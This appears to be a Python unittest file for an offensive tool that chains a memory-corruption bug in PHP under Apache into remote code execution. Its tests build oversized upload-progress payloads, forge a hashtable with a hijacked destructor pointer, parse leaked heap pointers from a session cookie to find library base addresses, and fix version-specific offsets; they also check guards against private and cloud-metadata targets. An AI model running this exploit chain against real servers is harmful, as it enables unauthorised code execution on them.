from __future__ import annotations

import json
import struct
import tempfile
import unittest
import urllib.parse
from pathlib import Path

from jlf_php2shell.chains import create_chain, list_chains
from jlf_php2shell.chains.base import ChainContext
from jlf_php2shell.chains.modphp_oom import (
    MODPHP_PROFILES,
    ModPhpOomChain,
    build_a1_body,
    build_a2_body,
    build_b1_leak_body,
    build_b2_body,
    build_fake_ht,
    load_profile,
    parse_cookie_leak,
)
from jlf_php2shell.cli import _build_parser, _modphp_oom_kwargs
from jlf_php2shell.http_client import HttpClient


class TestModPhpOomBuildersAndProfiles(unittest.TestCase):
    def test_chain_registered_and_cli_default_is_modphp_oom_and_no_lab(self) -> None:
        names = [c["name"] for c in list_chains()]
        self.assertIn("modphp-oom", names)
        self.assertIn("session-lfi", names)
        ap = _build_parser()
        import argparse
        sub = next(a for a in ap._actions if isinstance(a, argparse._SubParsersAction))
        self.assertNotIn("lab", sub.choices)
        self.assertIn("shell", sub.choices)
        self.assertIn("offsets", sub.choices)
        ns = ap.parse_args(["exploit", "-u", "http://example.com/index.php"])
        self.assertEqual(ns.chain, "modphp-oom")
        kw = _modphp_oom_kwargs(ns)
        self.assertEqual(kw["workers"], 150)
        self.assertEqual(kw["proof_mode"], "auto")

    def test_profile_loading_and_hex_normalization(self) -> None:
        p = load_profile("official-8.4.26-apache-trixie-amd64")
        self.assertEqual(p["dtor_offset"], 0x65EB60)
        self.assertEqual(p["zif_offset"], 0x465370)
        self.assertEqual(p["s_off"], 0xF8398)
        with self.assertRaises(ValueError):
            load_profile("nonexistent-profile")
        with tempfile.TemporaryDirectory() as td:
            f = Path(td) / "p.json"
            base = dict(p)
            base["dtor_offset"] = hex(0x1234)
            base["zif_offset"] = hex(0x5678)
            f.write_text(json.dumps(base))
            custom = load_profile("ignored", str(f))
            self.assertEqual(custom["dtor_offset"], 0x1234)
            self.assertEqual(custom["zif_offset"], 0x5678)

    def test_builder_shapes_and_carrier_limit(self) -> None:
        a1 = build_a1_body()
        self.assertGreater(len(a1), 1_000_000)
        self.assertIn(b"PHP_SESSION_UPLOAD_PROGRESS", a1)
        self.assertTrue(a1.endswith(b"--" + b"CCCCCCCCCC" + b"--\r\n"))
        b1 = build_b1_leak_body(MODPHP_PROFILES["official-8.4.26-apache-trixie-amd64"]["leak_spec"])
        self.assertEqual(len(b1), 33128677)
        a2 = build_a2_body()
        self.assertEqual(len(a2), 279369)

        ht = build_fake_ht(0x7F0000001000, 0x7F0000100000, b"id")
        self.assertEqual(len(ht), 384)
        self.assertEqual(struct.unpack_from("<Q", ht, 0x30)[0], 0x7F0000100000)  # pDestructor
        self.assertEqual(struct.unpack_from("<Q", ht, 0x20 + 0x50)[0], 0x7F0000001000 + 0x80)
        self.assertEqual(struct.unpack_from("<Q", ht, 0x90)[0], 2)
        with self.assertRaises(ValueError):
            build_fake_ht(1, 2, b"A" * 201)

        b2 = build_b2_body(ht, 0x7F0000001000)
        self.assertIn(ht, b2)
        self.assertIn(b'PHP_SESSION_UPLOAD_PROGRESS', b2)

    def test_parse_cookie_leak_from_synthetic_pointer_window(self) -> None:
        prof = dict(MODPHP_PROFILES["official-8.4.26-apache-trixie-amd64"])
        dtor = prof["dtor_offset"]
        lib_base = 0x7F1000000000
        zdtor_addr = lib_base + dtor
        main_chunk = 0x7F0FC0000000
        # Fill buffer: mostly zdtor pointers, plus main chunk pointers (bucket with 87 count wins)
        buf = bytearray()
        for _ in range(200):
            buf.extend(struct.pack("<Q", zdtor_addr))
        for _ in range(87):
            buf.extend(struct.pack("<Q", main_chunk + 0x400))
        # Other bucket that is larger (id bucket) should be excluded
        for j in range(500):
            buf.extend(struct.pack("<Q", 0x7F0F80000000 + j * 8))
        cookie_val = urllib.parse.quote_from_bytes(bytes(buf), safe="")
        raw_resp = (f"HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID={cookie_val}; path=/\r\nContent-Length: 0\r\n\r\n").encode()
        info = parse_cookie_leak(raw_resp, prof)
        self.assertEqual(info["libphp_base"], lib_base)
        self.assertEqual(info["main_candidates"][0], main_chunk)

        with self.assertRaises(ValueError):
            parse_cookie_leak(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n", prof)

    def test_callback_url_autofills_bound_collector_port(self) -> None:
        from jlf_php2shell.chains.modphp_oom import ModPhpOomShell
        c = HttpClient(timeout=3.0, allow_private=True, budget={"count": 0}, max_requests=10)
        ctx = ChainContext(client=c, timeout=3.0, deadline_s=10.0, max_requests=10, run_id="cb")
        sh = ModPhpOomShell(
            "http://127.0.0.1:1/index.php", context=ctx,
            proof_mode="oob", oob_bind="127.0.0.1",
            callback_url="http://127.0.0.1/cb",
        )
        try:
            port = sh.oob_server.port
            self.assertTrue(port > 0)
            self.assertEqual(sh.oob_url_base, f"http://127.0.0.1:{port}/cb")
        finally:
            sh.close()

    def test_chain_fails_closed_without_private_flag_and_on_closed_port(self) -> None:
        chain = ModPhpOomChain()
        # 1) Private loopback target without allow_private must stop in network policy (status FAILED, 0 exploit requests).
        c1 = HttpClient(timeout=3.0, allow_private=False, budget={"count": 0}, max_requests=50)
        ctx1 = ChainContext(client=c1, timeout=3.0, deadline_s=20.0, max_requests=50, run_id="t")
        r1 = chain.execute(url="http://127.0.0.1:1/index.php", context=ctx1, workers=1)
        self.assertFalse(r1.rce_confirmed)
        self.assertEqual(r1.status, "FAILED")
        self.assertIn("private", r1.details.lower())
        self.assertEqual(r1.requests_made, 0)

        # 2) Cloud metadata endpoint must never be contacted.
        c2 = HttpClient(timeout=3.0, allow_private=True, budget={"count": 0}, max_requests=50)
        ctx2 = ChainContext(client=c2, timeout=3.0, deadline_s=20.0, max_requests=50, run_id="t")
        r2 = chain.execute(url="http://169.254.169.254/index.php", context=ctx2, workers=1)
        self.assertFalse(r2.rce_confirmed)
        self.assertEqual(r2.status, "FAILED")

        # 3) Closed loopback port with allow_private: fails closed (no fake RCE).
        c3 = HttpClient(timeout=1.0, allow_private=True, budget={"count": 0}, max_requests=50)
        ctx3 = ChainContext(client=c3, timeout=1.0, deadline_s=25.0, max_requests=50, run_id="t")
        r3 = chain.execute(url="http://127.0.0.1:1/index.php", context=ctx3, workers=1, retries=1)
        self.assertFalse(r3.rce_confirmed)
        self.assertIn(r3.status, ("PREREQ_NOT_MET", "UNVERIFIED", "FAILED"))


if __name__ == "__main__":
    unittest.main()
